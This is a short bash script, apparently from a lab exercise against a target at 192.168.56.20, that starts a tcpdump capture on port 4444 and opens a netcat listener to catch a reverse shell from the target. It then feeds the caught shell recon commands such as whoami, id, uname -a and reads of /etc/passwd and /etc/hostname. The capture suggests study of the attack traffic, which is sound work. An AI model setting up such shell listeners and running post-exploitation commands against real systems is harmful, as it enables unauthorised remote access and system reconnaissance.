#!/bin/bash
# Part 1: listener plus capture for the netcat reverse shell from the target.
set -u
mkdir -p /home/kali/ms3/pcaps
IF=$(ip -o route get 192.168.56.20 2>/dev/null | sed -n 's/.* dev \([^ ]*\).*/\1/p' | head -1)
tcpdump -i "$IF" -w /home/kali/ms3/pcaps/part1-netcat.pcap -U 'tcp port 4444' > /tmp/tcpdump-nc.log 2>&1 &
TP=$!
sleep 4
echo "=== listener on 4444 ==="
( printf 'whoami\nid\nhostname\nuname -a\nls -l /etc/passwd\ncat /etc/hostname\nexit\n'; sleep 20 ) | timeout 150 nc -lvnp 4444 | tee /tmp/part1-netcat.txt
sleep 4
kill -INT $TP 2>/dev/null; sleep 3
capinfos /home/kali/ms3/pcaps/part1-netcat.pcap 2>/dev/null | head -12
